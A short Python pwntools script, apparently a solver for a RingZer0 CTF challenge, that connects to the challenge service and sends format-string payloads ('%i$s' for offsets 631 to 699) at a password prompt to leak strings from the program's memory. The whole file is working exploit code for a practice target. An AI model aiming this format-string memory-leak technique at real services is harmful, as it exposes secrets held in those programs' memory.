#!/usr/bin/env python3
from pwn import remote, context
import re
import time

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10109


def clean(b: bytes) -> str:
    return b.replace(b"\x00", b"").decode("latin1", "replace").replace("\r", "")


for i in range(631, 700):
    try:
        r = remote(HOST, PORT, timeout=8)
        r.recvuntil(b"Password:", timeout=5)
        payload = f"@@%{i}$s@@".encode()
        r.sendline(payload)
        time.sleep(0.05)
        out = clean(r.recv(timeout=1.5))
        r.close()
        m = re.search(r"@@(.*?)@@", out, re.S)
        val = m.group(1) if m else out.strip()
        val = val.replace("\n", "\\n")
        if val and "(null)" not in val and "wrong password" not in val[:20]:
            print(f"{i}: {val[:500]}", flush=True)
    except Exception as e:
        print(f"{i}: <{type(e).__name__}>", flush=True)
